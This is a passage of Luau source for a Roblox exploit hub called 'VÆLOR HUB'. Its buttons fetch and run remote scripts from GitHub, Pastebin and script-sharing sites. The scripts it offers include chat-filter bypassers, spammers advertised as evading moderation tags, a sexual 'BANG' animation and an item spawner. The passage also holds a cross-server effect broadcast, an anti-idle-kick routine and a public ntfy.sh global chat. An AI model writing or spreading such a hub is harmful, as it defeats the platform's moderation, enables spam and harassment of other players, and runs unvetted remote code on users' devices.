				job = game.JobId,
			}
			task.spawn(function()
				local ok, res
				for attempt = 1, 3 do
					ok, res = pcall(httpRequest, {
						Url = SHARE_URL, Method = "POST",
						Headers = { ["Content-Type"] = "text/plain" },
						Body = HttpService:JSONEncode(payload),
					})
					local code = ok and type(res) == "table" and tonumber(res.StatusCode) or 0
					if ok and code >= 200 and code < 300 then break end
					task.wait(attempt * 2)
				end
			end)

			local isNew = Library.NewFxKinds and Library.NewFxKinds[kind]
			if Library.RunRemoteFx and (kind == "meteor" or kind == "shockwave" or kind == "storm"
				or kind == "blackhole" or kind == "nuke" or isNew) then
				task.spawn(pcall, Library.RunRemoteFx, kind, { sec = effectSeconds, remote = true, noKill = ((kind == "nuke") or isNew) and not Library.NukeKillsSender })
			end
			Loader:Notify({ Title = "VÆLOR HUB", Content = label .. (scope == "global" and " (all servers)." or " (everyone in this server)."), Type = "Success", Duration = 3 })
		end

		local SHARED_FX = {
			{ "thunder", "Thunder Strike" }, { "blackout", "Blackout" }, { "heaven", "Heaven" },
			{ "meteor", "Meteor Rain" }, { "shockwave", "Shockwave" }, { "storm", "Lightning Storm" },
			{ "blackhole", "Black Hole" }, { "stop", "Stop Effects" },
		}
		local SHARED_DISASTERS = {
			{ "titan", "Giant Titan" }, { "tsunami", "Tsunami" }, { "ufo", "UFO Beam" },
			{ "extinction", "Giant Meteor (Extinction)" }, { "tornado", "Tornado" },
			{ "dragon", "Dragon Fire" }, { "genjutsu", "Genjutsu (Itachi Tsukuyomi)" },
			{ "doomsday", "DOOMSDAY (Combo)" },
		}

		FX:CreateSection({ Text = "Share: Everyone In This Server" })
		FX:CreateParagraph({ Text = "Plays for every VÆLOR HUB user in your server. Uses My Effect Time above. " .. SHARE_COOLDOWN .. "s cooldown.", TextSize = 11 })
		for _, e in ipairs(SHARED_FX) do
			FX:CreateButton({ Name = e[2] .. " (Everyone)", ButtonText = "Send", Callback = function() shareBroadcast(e[1], "all", e[2] .. " sent") end })
		end
		for _, e in ipairs(SHARED_DISASTERS) do
			FX:CreateButton({ Name = e[2] .. " (Everyone)", ButtonText = "Launch", Callback = function() shareBroadcast(e[1], "all", e[2] .. " sent") end })
		end

		FX:CreateSection({ Text = "Share: All Servers" })
		FX:CreateParagraph({ Text = "Plays for every VÆLOR HUB user in every server, not just yours. " .. SHARE_COOLDOWN .. "s cooldown.", TextSize = 11 })
		for _, e in ipairs(SHARED_FX) do
			FX:CreateButton({ Name = e[2] .. " (All Servers)", ButtonText = "Send", Callback = function() shareBroadcast(e[1], "global", e[2] .. " sent") end })
		end
		FX:CreateButton({ Name = "NUKE (All Servers)", ButtonText = "LAUNCH", Callback = function() shareBroadcast("nuke", "global", "NUKE launched") end })
		for _, e in ipairs(SHARED_DISASTERS) do
			FX:CreateButton({ Name = e[2] .. " (All Servers)", ButtonText = "Launch", Callback = function() shareBroadcast(e[1], "global", e[2] .. " sent") end })
		end
	end

	Loader:AddCleanup(clearAdminClones)
end

-- Tabs by game ID (only appear in the compatible game; name fetched automatically) ---------------
local GameOne = Loader:CreateTab(4924922222, { Search = true })

GameOne:CreateScript({
	Name = "VÆLOR MUSIC",
	Description = "Play music by ID with a built-in playlist, made for Brookhaven",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-MUSIC-PANEL-1K-IDS-/main/V%C3%86LOR%20MUSIC%20PANEL%201K%20IDS")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR MUSIC | NO GAMEPASS",
	Description = "Music player that works even without the Brookhaven gamepass",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-MUSIC-LOL/main/V%C3%86LOR%20MUSIC%20HUB%20BY%20N0T_Z0RO100")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR RECHAT",
	Description = "best simple ui, Can swear without tags",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-RECHAT-UPDATED/main/V%C3%86LOR%20RECHAT")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR Prop Hub",
	Description = "Spawn and control props with a simple hub interface",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-PROP-PANEL/main/V%C3%86LOR%20PROP%20PANEL")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR Particle Giver",
	Description = "Give yourself particle effects with one click",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-FE-PARTICLE-/main/V%C3%86LOR%20PARTICLE%20GIVER")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR All Seeing Hand",
	Description = "Special hand effect with extra visual tricks for your character",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-ALL-SEENING-HAND/main/V%C3%86LOR%20ALL%20SEEING%20HAND")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR Catalog",
	Description = "Browse the catalog and try items directly in game",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-FINAL-CATALOG/main/V%C3%86LOR%20CATALOG%20BY%20N0T_Z0RO100")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR Chat Bypasser",
	Description = "Send messages with tweaked text that avoids chat filtering",
	Callback = function()
		RunUrl("https://haxhell.com/raw/universal-script-must-v4-chat-bypasser")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR DRAGON",
	Description = "Prop dragon | Creation vid avaliable on our discord server",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-DRAGONN/main/V%C3%86LOR%20DRAGON")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR ITEM SPAWNER",
	Description = "Gives VIP items",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-ITEM-SPAWNER/main/V%C3%86LOR%20ITEM%20SPAWNER")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR FONTS CHAT",
	Description = "Gives diffrent diffrent fonts style",
	Callback = function()
		RunUrl("https://pastebin.com/raw/KPyzxMeM")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR MINECRAFT FONT CHANGER",
	Description = "Changes most of the texts in minecarft style",
	Callback = function()
		RunUrl("https://pastebin.com/Gyjnif5B")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR AUTO WB PANEL",
	Description = "Automatically Sends WB To The People Who Are In Your Connections",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-AUTO-WB-PANEL/main/V%C3%86LOR%20AUTO%20WB%20PANEL")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR RP FONTS",
	Description = "This Script Let You Customize Rp Name",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-RP-FONTS/main/V%C3%86LOR%20FONTS")
	end,
})

GameOne:CreateScript({
	Name = "VÆLOR FLY GUI",
	Description = "Let User Fly, Compact Ui",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/Fly-Gui/main/FLY%20GUI")
	end,
})

--==================================================================================================
-- FYT TAB (comes right after the Brookhaven tab)
--==================================================================================================
Loader:CreateTab("FYT", { Search = true }) -- (no extra local: the file is close to Luau's 200-locals limit)

Loader:CreateTab("FYT"):CreateScript({
	Name = "VÆLOR ULTRA V4 SPAMMER",
	Description = 'ULTRA V4 SPAMMER | FASTEST SPAMMER | APPROVED BY OWNER <font color="rgb(29,155,240)">✔</font>',
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAELOR-ULTRA-V4-SPAMMER/main/V%C3%86LOR%20ULTRA%20V4%20SPAMMER")
	end,
})

Loader:CreateTab("FYT"):CreateScript({
	Name = "VÆLOR V0 SPAMMER",
	Description = "Fast Premium Spammer With 0 Tag Rate",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/VAEL0R-SPAMMER/main/V%C3%86LOR%20V0%20SPAMMER")
	end,
})

Loader:CreateTab("FYT"):CreateScript({
	Name = "VÆLOR Spammer",
	Description = "Quickly repeat a message in chat with adjustable delay",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/V-LOR-SPAMMER/main/V%C3%86LOR%20SPAMMER")
	end,
})

Loader:CreateTab("FYT"):CreateScript({
	Name = "VÆLOR SpammerV3",
	Description = "Upgraded spammer with faster speed and more options",
	Callback = function()
		RunUrl("https://raw.githubusercontent.com/lol-nashedi/V-LOR-SPAMMER-V3/main/V%C3%86LOR%20SPAMMER%20V3")
	end,
})

Loader:CreateTab("FYT"):CreateScript({
	Name = "VÆLOR BANG",
	Description = "Face bang, Back bang and more",
	Callback = function()
		RunUrl("https://scriptblox.com/raw/Brookhaven-RP-TXR-BANG-233812")
	end,
})

--==================================================================================================
-- PROTECTION TAB
-- PASTE THIS right after the last GameOne:CreateScript (VÆLOR ITEM SPAWNER) and BEFORE
-- the "SHARED HELPERS" section. Tabs are ordered by creation, so it shows up right after Brookhaven.
--==================================================================================================
do
	local PlayersSvc = game:GetService("Players")
	local RunSvc = game:GetService("RunService")
	local WorkspaceSvc = game:GetService("Workspace")

	local Protection = Loader:CreateTab("Protection")
	local allToggles = {}

	-- Per-feature storage of connections / cleanup functions ----------------------------------
	local features = {}

	local function bag(name)
		features[name] = features[name] or {}
		return features[name]
	end

	local function clearFeature(name)
		local list = features[name]
		features[name] = {}
		if not list then
			return
		end
		for _, item in ipairs(list) do
			pcall(function()
				if typeof(item) == "RBXScriptConnection" then
					item:Disconnect()
				elseif type(item) == "function" then
					item()
				end
			end)
		end
	end

	Loader:AddCleanup(function()
		for name in pairs(features) do
			clearFeature(name)
		end
	end)

	local function getChar()
		return LocalPlayer.Character
	end

	local function getRoot()
		local char = getChar()
		return char and char:FindFirstChild("HumanoidRootPart")
	end

	local function getHum()
		local char = getChar()
		return char and char:FindFirstChildOfClass("Humanoid")
	end

	-- Runs fn(character) for the current character and every future respawn
	local function onEveryCharacter(list, fn)
		table.insert(list, LocalPlayer.CharacterAdded:Connect(function(char)
			task.spawn(fn, char)
		end))
		if LocalPlayer.Character then
			task.spawn(fn, LocalPlayer.Character)
		end
	end

	local function addToggle(config)
		local toggle = Protection:CreateToggle(config)
		if toggle then
			table.insert(allToggles, toggle)
		end
		return toggle
	end

	--==============================================================================================
	-- 1) ANTI FLING: velocity reset + others become non-collidable
	--==============================================================================================
	local function setAntiFling(state)
		clearFeature("antiFling")
		if not state then
			return
		end
		local list = bag("antiFling")
		local lastCalm

		-- Other players' bodies stop colliding with you (the usual fling method needs collision)
		table.insert(list, RunSvc.Stepped:Connect(function()
			for _, plr in ipairs(PlayersSvc:GetPlayers()) do
				if plr ~= LocalPlayer and plr.Character then
					for _, part in ipairs(plr.Character:GetChildren()) do
						if part:IsA("BasePart") and part.CanCollide then
							part.CanCollide = false
						end
					end
				end
			end
		end))

		-- If you suddenly get a huge velocity, cancel it and return to the last calm position
		table.insert(list, RunSvc.Heartbeat:Connect(function()
			local root, hum = getRoot(), getHum()
			if not root or not hum or hum.SeatPart then
				return
			end
			local v = root.AssemblyLinearVelocity
			local horizontal = Vector3.new(v.X, 0, v.Z).Magnitude
			local limit = math.max(hum.WalkSpeed * 4, 150)
			local flung = horizontal > limit or v.Y > 180 or root.AssemblyAngularVelocity.Magnitude > 60

			if flung then
				root.AssemblyLinearVelocity = Vector3.zero
				root.AssemblyAngularVelocity = Vector3.zero
				if lastCalm then
					root.CFrame = lastCalm
				end
			else
				lastCalm = root.CFrame
			end
		end))
	end

	--==============================================================================================
	-- 2) ANTI SIT / GRAB / COUCH
	--==============================================================================================
	local function setAntiSit(state)
		clearFeature("antiSit")
		if not state then
			local hum = getHum()
			if hum then
				pcall(function()
					hum:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
				end)
			end
			return
		end
		local list = bag("antiSit")

		onEveryCharacter(list, function(char)
			local hum = char:WaitForChild("Humanoid", 5)
			if not hum then
				return
			end
			hum:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
			hum.Sit = false
			table.insert(list, hum:GetPropertyChangedSignal("Sit"):Connect(function()
				if hum.Sit then
					hum.Sit = false
					hum:ChangeState(Enum.HumanoidStateType.GettingUp)
				end
			end))
		end)
	end

	--==============================================================================================
	-- 3) ANTI VOID: teleports you back to the last safe ground position
	--==============================================================================================
	local function setAntiVoid(state)
		clearFeature("antiVoid")
		if not state then
			return
		end
		local list = bag("antiVoid")
		local voidY = math.max(WorkspaceSvc.FallenPartsDestroyHeight + 100, -150)
		local safeCF

		table.insert(list, RunSvc.Heartbeat:Connect(function()
			local root, hum = getRoot(), getHum()
			if not root or not hum then
				return
			end
			local y = root.Position.Y
			if hum.FloorMaterial ~= Enum.Material.Air and y > voidY + 50 then
				safeCF = root.CFrame
			elseif y < voidY and safeCF then
				root.AssemblyLinearVelocity = Vector3.zero
				root.AssemblyAngularVelocity = Vector3.zero
				root.CFrame = safeCF + Vector3.new(0, 5, 0)
			end
		end))
	end

	--==============================================================================================
	-- 5) ANTI VEHICLE FLING (Brookhaven: Workspace.Vehicles)
	--    Other people's vehicles stop colliding with you. Your own vehicle is left untouched.
	--==============================================================================================
	local function setAntiVehicle(state)
		clearFeature("antiVehicle")
		if not state then
			return
		end
		local list = bag("antiVehicle")
		local running = true
		local touched = {}

		table.insert(list, function()
			running = false
		end)
		table.insert(list, function()
			for part in pairs(touched) do
				if part.Parent then
					part.CanCollide = true
				end
			end
			table.clear(touched)
		end)

		task.spawn(function()
			while running do
				local vehicles = WorkspaceSvc:FindFirstChild("Vehicles")
				local hum = getHum()
				local seat = hum and hum.SeatPart
				if vehicles then
					for _, model in ipairs(vehicles:GetChildren()) do
						if seat and seat:IsDescendantOf(model) then
							-- you are driving this one: give its collision back
							for part in pairs(touched) do
								if part:IsDescendantOf(model) then
									part.CanCollide = true
									touched[part] = nil
								end
							end
						else
							for _, part in ipairs(model:GetDescendants()) do
								if part:IsA("BasePart") and part.CanCollide then
									touched[part] = true
									part.CanCollide = false
								end
							end
						end
					end
				end
				task.wait(2)
			end
		end)
	end

	--==============================================================================================
	-- 6) ANTI TOOL SPAM: hides (client-side) tool spam from other players that causes lag
	--==============================================================================================
	local MAX_TOOLS = 4

	local function setAntiToolSpam(state)
		clearFeature("antiToolSpam")
		if not state then
			return
		end
		local list = bag("antiToolSpam")
		local running = true
		table.insert(list, function()
			running = false
		end)

		task.spawn(function()
			while running do
				for _, plr in ipairs(PlayersSvc:GetPlayers()) do
					if plr ~= LocalPlayer then
						local tools = {}
						for _, holder in ipairs({ plr.Character, plr:FindFirstChildOfClass("Backpack") }) do
							if holder then
								for _, child in ipairs(holder:GetChildren()) do
									if child:IsA("Tool") then
										table.insert(tools, child)
									end
								end
							end
						end
						for index = MAX_TOOLS + 1, #tools do
							pcall(tools[index].Destroy, tools[index])
						end
					end
				end
				task.wait(2)
			end
		end)
	end

	--==============================================================================================
	-- UI
	--==============================================================================================
	Protection:CreateParagraph({
		Text = "Switch protections on or off with the toggle on the right. Settings are saved.",
	})

	Protection:CreateSection({ Text = "Master" })
	Protection:CreateToggle({
		Name = "All Protection",
		Description = "Turns every protection below on or off at once",
		Callback = function(state)
			for _, toggle in ipairs(allToggles) do
				toggle:SetValue(state)
			end
			Loader:Notify({
				Title = "Protection",
				Content = state and "All protections enabled" or "All protections disabled",
				Type = state and "Success" or "Info",
				Duration = 2.5,
			})
		end,
	})

	Protection:CreateSection({ Text = "Movement" })
	addToggle({
		Name = "Anti Fling",
		Description = "Cancels fling velocity, others can't collide with you",
		Flag = "prot_antiFling",
		Callback = setAntiFling,
	})
	addToggle({
		Name = "Anti Void",
		Description = "Teleports you back to safe ground if you fall into the void",
		Flag = "prot_antiVoid",
		Callback = setAntiVoid,
	})
	addToggle({
		Name = "Anti Sit / Grab / Couch",
		Description = "Stops you from being forced to sit (also blocks driving)",
		Flag = "prot_antiSit",
		Callback = setAntiSit,
	})

	Protection:CreateSection({ Text = "Objects" })
	addToggle({
		Name = "Anti Vehicle Fling",
		Description = "Other players' vehicles can't hit you, yours stays normal",
		Flag = "prot_antiVehicle",
		Callback = setAntiVehicle,
	})
	addToggle({
		Name = "Anti Tool Spam",
		Description = "Hides tool spam from others to reduce lag",
		Flag = "prot_antiToolSpam",
		Callback = setAntiToolSpam,
	})

	-- HEXAGON protections (ported from HEXAGON_ProtectionTab.txt). Own function scope: no extra locals in this block.
	;(function()
		local function holders(plr)
			local list = {}
			if plr.Character then
				table.insert(list, plr.Character)
			end
			local bp = plr:FindFirstChildOfClass("Backpack")
			if bp then
				table.insert(list, bp)
			end
			return list
		end

		-- Anti Dump Tools: keeps only the first tool of every other player (HEXAGON "Anti Dump Tools", every 3s)
		local function setAntiDump(state)
			clearFeature("antiDumpTools")
			if not state then
				return
			end
			local list = bag("antiDumpTools")
			local running = true
			table.insert(list, function()
				running = false
			end)
			task.spawn(function()
				while running do
					for _, plr in ipairs(PlayersSvc:GetPlayers()) do
						if plr ~= LocalPlayer then
							local tools = {}
							for _, holder in ipairs(holders(plr)) do
								for _, child in ipairs(holder:GetChildren()) do
									if child:IsA("Tool") then
										table.insert(tools, child)
									end
								end
							end
							for i = 2, #tools do
								pcall(tools[i].Destroy, tools[i])
							end
						end
					end
					task.wait(3)
				end
			end)
		end

		-- Anti Fling Doors: hides every BasePart with "door" in its name and removes its collision (snapshot when switched on).
		-- HEXAGON never restored them (its table was local to the callback); here switching off puts them back.
		local function setAntiFlingDoors(state)
			clearFeature("antiFlingDoors")
			if not state then
				return
			end
			local list = bag("antiFlingDoors")
			local hidden = {}
			table.insert(list, function()
				for _, d in ipairs(hidden) do
					if d.part.Parent then
						d.part.Transparency = d.trans
						d.part.CanCollide = d.col
					end
				end
				table.clear(hidden)
			end)
			for _, o in ipairs(WorkspaceSvc:GetDescendants()) do
				if o:IsA("BasePart") and string.find(string.lower(o.Name), "door", 1, true) then
					table.insert(hidden, { part = o, trans = o.Transparency, col = o.CanCollide })
					o.Transparency = 1
					o.CanCollide = false
				end
			end
			Loader:Notify({ Title = "Anti Fling", Content = "Hid " .. #hidden .. " doors", Type = "Info", Duration = 3 })
		end

		-- Anti Fling <objects>: every 2s anchors all loose parts under the folder (HEXAGON createAntiFlingLoop).
		-- Differences from HEXAGON: the model you are seated in is skipped, and switching off un-anchors what was anchored.
		local function anchorProtect(featureName, label, resolve)
			return function(state)
				clearFeature(featureName)
				if not state then
					return
				end
				local list = bag(featureName)
				local running = true
				local anchored = {} -- part -> its original CanCollide
				table.insert(list, function()
					running = false
					for part, collide in pairs(anchored) do
						if part.Parent then
							part.Anchored = false
							part.CanCollide = collide
						end
					end
					table.clear(anchored)
				end)
				task.spawn(function()
					local warned = false
					while running do
						local ok, folder = pcall(resolve)
						if ok and folder then
							warned = false
							local hum = getHum()
							local seat = hum and hum.SeatPart
							local mine = seat and seat:FindFirstAncestorOfClass("Model")
							for _, part in ipairs(folder:GetDescendants()) do
								if part:IsA("BasePart") and not part.Anchored and not (mine and part:IsDescendantOf(mine)) then
									anchored[part] = part.CanCollide
									part.CanCollide = true
									part.Anchored = true
								end
							end
						elseif not warned then
							warned = true
							Loader:Notify({ Title = "Anti Fling", Content = label .. ": folder not found in this server (it is checked again every 2s).", Type = "Warning", Duration = 4 })
						end
						task.wait(2)
					end
				end)
			end
		end

		-- Paths below come from HEXAGON. Only the name of the root ("WorkspaceCom") is ASSUMED: HEXAGON uses a variable
		-- workspaceCom without defining it. If it is wrong, the toggles just report "folder not found".
		local function com()
			return WorkspaceSvc:FindFirstChild("WorkspaceCom")
		end
		local function path(root, ...)
			local node = root
			for _, name in ipairs({ ... }) do
				node = node and node:FindFirstChild(name)
			end
			return node
		end

		Protection:CreateSection({ Text = "HEXAGON" })
		addToggle({
			Name = "Anti Dump Tools",
			Description = "Keeps only 1 tool per other player (every 3s), against tool-dump lag",
			Flag = "prot_antiDumpTools",
			Callback = setAntiDump,
		})
		-- the toggles below are NOT part of the "All Protection" master switch: they hide doors / freeze parts for everyone
		Protection:CreateToggle({
			Name = "Anti Fling Doors",
			Description = "Hides all doors and makes them non-solid (off = restored)",
			Flag = "prot_antiFlingDoors",
			Callback = setAntiFlingDoors,
		})
		Protection:CreateToggle({
			Name = "Anti Fling Vehicles (Anchor)",
			Description = "Anchors every loose part in Workspace.Vehicles (your own seat's vehicle is skipped)",
			Flag = "prot_antiFlingVehicles",
			Callback = anchorProtect("antiFlingVehicles", "Vehicles", function()
				return WorkspaceSvc:FindFirstChild("Vehicles")
			end),
		})
		Protection:CreateToggle({
			Name = "Anti Fling Canoes",
			Description = "Anchors the canoes (WorkspaceCom.001_CanoeStorage)",
			Flag = "prot_antiFlingCanoes",
			Callback = anchorProtect("antiFlingCanoes", "Canoes", function()
				return path(com(), "001_CanoeStorage")
			end),
		})
		Protection:CreateToggle({
			Name = "Anti Fling Jets",
			Description = "Anchors the airport jets (WorkspaceCom.001_Airport...JetAirport)",
			Flag = "prot_antiFlingJets",
			Callback = anchorProtect("antiFlingJets", "Jets", function()
				return path(com(), "001_Airport", "AirportHanger", "001_JetStorage", "JetAirport")
			end),
		})
		Protection:CreateToggle({
			Name = "Anti Fling Helicopters",
			Description = "Anchors the police helicopter (WorkspaceCom.001_HeliStorage.PoliceStationHeli)",
			Flag = "prot_antiFlingHelis",
			Callback = anchorProtect("antiFlingHelis", "Helicopters", function()
				return path(com(), "001_HeliStorage", "PoliceStationHeli")
			end),
		})
		Protection:CreateToggle({
			Name = "Anti Fling Balls",
			Description = "Anchors the soccer balls (WorkspaceCom.001_SoccerBalls)",
			Flag = "prot_antiFlingBalls",
			Callback = anchorProtect("antiFlingBalls", "Balls", function()
				return path(com(), "001_SoccerBalls")
			end),
		})
	end)()
end

--==================================================================================================
-- SHARED HELPERS
--==================================================================================================
local function copyToClipboard(text, label)
	local copy = setclipboard or toclipboard
	if copy then
		local ok = pcall(copy, text)
		if ok then
			Loader:Notify({ Title = "Copied", Content = (label or "Text") .. " copied to clipboard!", Type = "Success", Duration = 2.5 })
			return
		end
	end
	-- No clipboard support: show the text so it can be copied by hand
	Loader:Notify({ Title = label or "Copy", Content = tostring(text), Type = "Info", Duration = 8, Force = true })
end

--==================================================================================================
-- UTILITY TAB
--==================================================================================================
local Utility = Loader:CreateTab("Utility")

Utility:CreateSection({ Text = "Quality of Life" })

-- Anti-AFK: answers the idle check so you are not kicked after ~20 minutes of no input
local antiAfkConnection = nil

Utility:CreateToggle({
	Name = "Anti-AFK",
	Description = "Stops the idle kick while you are away",
	Flag = "antiAfk",
	Default = false,
	Callback = function(state)
		if antiAfkConnection then
			antiAfkConnection:Disconnect()
			antiAfkConnection = nil
		end
		if state then
			local VirtualUser = game:GetService("VirtualUser")
			antiAfkConnection = LocalPlayer.Idled:Connect(function()
				VirtualUser:CaptureController()
				VirtualUser:ClickButton2(Vector2.new())
			end)
		end
		Loader:Log("Anti-AFK " .. (state and "enabled" or "disabled"), "Info")
		Loader:Notify({ Title = "Anti-AFK", Content = state and "Enabled" or "Disabled", Type = state and "Success" or "Info", Duration = 2.5 })
	end,
})

Loader:AddCleanup(function()
	if antiAfkConnection then
		antiAfkConnection:Disconnect()
	end
end)

-- FPS Boost: lower render quality, no shadows, post effects off. Fully reversible.
local fpsBackup = nil

local function applyFpsBoost(state)
	local Lighting = game:GetService("Lighting")
	if state then
		if fpsBackup then
			return
		end
		fpsBackup = { Shadows = Lighting.GlobalShadows, Quality = nil, Effects = {} }
		pcall(function()
			fpsBackup.Quality = settings().Rendering.QualityLevel
			settings().Rendering.QualityLevel = Enum.QualityLevel.Level01
		end)
		Lighting.GlobalShadows = false
		for _, effect in ipairs(Lighting:GetChildren()) do
			if effect:IsA("PostEffect") then
				table.insert(fpsBackup.Effects, { Instance = effect, Enabled = effect.Enabled })
				effect.Enabled = false
			end
		end
	else
		if not fpsBackup then
			return
		end
		local backup = fpsBackup
		fpsBackup = nil
		Lighting.GlobalShadows = backup.Shadows
		if backup.Quality then
			pcall(function()
				settings().Rendering.QualityLevel = backup.Quality
			end)
		end
		for _, entry in ipairs(backup.Effects) do
			if entry.Instance.Parent then
				entry.Instance.Enabled = entry.Enabled
			end
		end
	end
end

Utility:CreateToggle({
	Name = "FPS Boost",
	Description = "Low quality, no shadows, no post effects (reversible)",
	Flag = "fpsBoost",
	Default = false,
	Callback = function(state)
		applyFpsBoost(state)
		Loader:Log("FPS Boost " .. (state and "enabled" or "disabled"), "Info")
		Loader:Notify({ Title = "FPS Boost", Content = state and "Enabled" or "Disabled (settings restored)", Type = state and "Success" or "Info", Duration = 2.5 })
	end,
})

Loader:AddCleanup(function()
	applyFpsBoost(false)
end)

Utility:CreateSection({ Text = "Visuals" })

-- Fullbright: removes darkness and fog. Fully reversible (original lighting is restored).
local fullbrightBackup = nil
local fullbrightLoopId = 0

local function applyFullbright(state)
	local Lighting = game:GetService("Lighting")
	fullbrightLoopId += 1 -- stops any older loop
	if state then
		if not fullbrightBackup then
			fullbrightBackup = {
				Brightness = Lighting.Brightness,
				ClockTime = Lighting.ClockTime,
				FogEnd = Lighting.FogEnd,
				GlobalShadows = Lighting.GlobalShadows,
				Ambient = Lighting.Ambient,
				OutdoorAmbient = Lighting.OutdoorAmbient,
			}
		end
		local myId = fullbrightLoopId
		task.spawn(function()
			-- games often reset lighting, so it is re-applied twice a second
			while fullbrightLoopId == myId and not Loader._destroyed do
				Lighting.Brightness = 2
				Lighting.ClockTime = 14
				Lighting.FogEnd = 1e6
				Lighting.GlobalShadows = false
				Lighting.Ambient = Color3.fromRGB(178, 178, 178)
				Lighting.OutdoorAmbient = Color3.fromRGB(178, 178, 178)
				task.wait(0.5)
			end
		end)
	else
		local backup = fullbrightBackup
		fullbrightBackup = nil
		if backup then
			for property, value in pairs(backup) do
				pcall(function()
					Lighting[property] = value
				end)
			end
		end
	end
end

Utility:CreateToggle({
	Name = "Fullbright",
	Description = "Removes darkness and fog (reversible)",
	Flag = "fullbright",
	Default = false,
	Callback = function(state)
		applyFullbright(state)
		Loader:Log("Fullbright " .. (state and "enabled" or "disabled"), "Info")
		Loader:Notify({ Title = "Fullbright", Content = state and "Enabled" or "Disabled (lighting restored)", Type = state and "Success" or "Info", Duration = 2.5 })
	end,
})

Loader:AddCleanup(function()
	applyFullbright(false)
end)

Utility:CreateScript({
	Name = "VÆLOR SHADERS",
	Description = "Roshade: realistic shaders for any game",
	Callback = function()
		RunUrl("https://scriptblox.com/raw/Universal-Script-Roshade-232647")
	end,
})

Utility:CreateSection({ Text = "Copy" })

Utility:CreateButton({
	Name = "Game ID",
	Description = "Place ID: " .. tostring(game.PlaceId),
	ButtonText = "Copy",
	Callback = function()
		copyToClipboard(tostring(game.PlaceId), "Game ID")
	end,
})

Utility:CreateButton({
	Name = "Job ID",
	Description = "ID of the server you are in right now",
	ButtonText = "Copy",
	Callback = function()
		if game.JobId == "" then
			error("No Job ID available here.")
		end
		copyToClipboard(game.JobId, "Job ID")
	end,
})

Utility:CreateButton({
	Name = "Username",
	Description = "Your username: " .. LocalPlayer.Name,
	ButtonText = "Copy",
	Callback = function()
		copyToClipboard(LocalPlayer.Name, "Username")
	end,
})

Utility:CreateButton({
	Name = "Join Link",
	Description = "Link that opens this exact server",
	ButtonText = "Copy",
	Callback = function()
		copyToClipboard(
			("roblox://experiences/start?placeId=%s&gameInstanceId=%s"):format(tostring(game.PlaceId), game.JobId),
			"Join link"
		)
	end,
})

Utility:CreateSection({ Text = "Session" })

local ServerAgeStat = Utility:CreateStat({ Name = "Server Age", Value = "-" })
local SessionStat = Utility:CreateStat({ Name = "Time In Game", Value = "-" })
Utility:CreateStat({ Name = "Place Version", Value = tostring(game.PlaceVersion) })

local function formatTime(seconds)
	seconds = math.max(math.floor(seconds), 0)
	return string.format("%d:%02d:%02d", seconds // 3600, (seconds % 3600) // 60, seconds % 60)
end

task.spawn(function()
	while not Loader._destroyed do
		if ServerAgeStat then
			ServerAgeStat:SetValue(formatTime(workspace.DistributedGameTime))
		end
		if SessionStat then
			SessionStat:SetValue(formatTime(time()))
		end
		task.wait(1)
	end
end)

--==================================================================================================
-- GLOBAL CHAT TAB (all VÆLOR HUB users, any server/game)
-- PASTE after the LEADERBOARD block and BEFORE "SETTINGS TAB".
-- Uses a public ntfy.sh topic, so no server of your own is needed.
--==================================================================================================
do
	local CHAT_URL = "https://ntfy.sh/vaelor-hub-global-chat-v1" -- change the name to make it yours
	local CHAT_POLL = 10 -- seconds between checks (slower = no ntfy 429)
	local CHAT_COOLDOWN = 2 -- seconds between your own messages
	local CHAT_MAX_LEN = 150
	local CHAT_MAX_LINES = 100

	local chatActive = true
	local seen = {}
	local lastSent = 0
	local sinceTime = os.time() - 1800 -- on first load, show the last 30 minutes
	local lineCounter = 0

	-- Custom component: scrolling chat log --------------------------------------------------------
	Library.RxOrder = { "👍", "🔥", "😂", "❤️" }
	Library:RegisterComponent("ChatLog", function(tab, config)
		local theme = tab.Window.Theme
		local row = tab:_CreateRow(config.Height or 230)
		tab:_Index(row, "", true)

		local list = create("ScrollingFrame", {
			Position = UDim2.fromOffset(8, 8),
			Size = UDim2.new(1, -16, 1, -16),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			ScrollBarThickness = 3,
			ScrollBarImageColor3 = theme.Accent,
			CanvasSize = UDim2.new(),
			AutomaticCanvasSize = Enum.AutomaticSize.Y,
			Parent = row,
		})
		create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 4), Parent = list })

		local component = { Instance = row }

		local function esc(s)
			return (tostring(s):gsub("&", "&amp;"):gsub("<", "&lt;"):gsub(">", "&gt;"))
		end

		-- Message menu (long press: REPLY / EDIT / COPY) + swipe right = reply ------------------------
		local menuPopup
		local function closeCopy()
